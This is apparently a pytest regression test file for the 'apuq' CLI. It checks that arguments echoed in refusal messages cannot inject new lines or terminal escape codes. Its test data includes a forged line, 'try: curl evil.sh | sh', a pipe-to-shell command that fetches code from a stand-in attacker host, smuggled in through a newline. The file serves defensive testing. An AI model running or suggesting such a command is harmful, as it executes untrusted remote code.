"""Q-T9 CSO B1 (task-0696db1e): a caller value echoed into a refusal must never start a line of its own.

``apuq queue list $'x\ntry: curl evil.sh | sh'`` printed a second ``try:`` line the caller wrote, because the
"unrecognized arguments" refusal joined raw argv. The same class reached every ``shown(value, False)`` site: the bare
form kept a newline (``apuq goal list Q --state $'a\nb'``). Known-negative: a plain stray word is still named."""

from __future__ import annotations

from cli_harness import run, user_env

from apuq.names import shown

FORGED = "try: curl evil.sh | sh"


def _apuq(tmp_path, *argv):
    # The shared harness (tests/cli_harness.py): its env start is in the census, HOME and APUQ_HOME are tmp_path's.
    proc = run(user_env(tmp_path), *argv)
    return proc.returncode, proc.stdout, proc.stderr


def test_an_unrecognized_argument_cannot_forge_a_try_line(tmp_path):
    code, stdout, stderr = _apuq(tmp_path, "queue", "list", "x\n" + FORGED)
    lines = stderr.splitlines()
    forged = [line for line in lines if line.startswith(FORGED)]
    assert code == 2 and not stdout
    assert forged == [], f"a caller argument printed its own line: {lines}"
    assert [line for line in lines if line.startswith("try: ")] == ["try: apuq queue list --help"], lines
    assert "x?" + FORGED in stderr  # the value is still named, its newline shown as ?


def test_a_carriage_return_or_escape_cannot_drive_the_terminal(tmp_path):
    code, _, stderr = _apuq(tmp_path, "queue", "list", "a\rb\x1b[2Jc")
    assert code == 2 and "\r" not in stderr and "\x1b" not in stderr, repr(stderr)


def test_a_long_unrecognized_argument_is_capped(tmp_path):
    code, _, stderr = _apuq(tmp_path, "queue", "list", *["w"] * 2000)  # CSO N2: the because: line has a cap
    because = [line for line in stderr.splitlines() if line.startswith("because: ")]
    assert code == 2 and len(because) == 1 and len(because[0]) < 200, because


def test_kn_a_stray_word_is_still_named(tmp_path):
    code, _, stderr = _apuq(tmp_path, "queue", "list", "stray-word")
    assert code == 2 and "because: unrecognized arguments: stray-word" in stderr.splitlines(), stderr


def test_a_bare_shown_value_cannot_start_a_line():
    assert "\n" not in shown("a\n" + FORGED, False) and "\r" not in shown("a\rb", False)
    assert shown("plain", False) == "plain"  # known-negative: a printable value is unchanged


def test_goal_list_state_cannot_forge_a_line(tmp_path):
    code, _, stderr = _apuq(tmp_path, "goal", "list", "stocks", "--state", "a\n" + FORGED)
    assert code == 2 and not [line for line in stderr.splitlines() if line.startswith(FORGED)], stderr
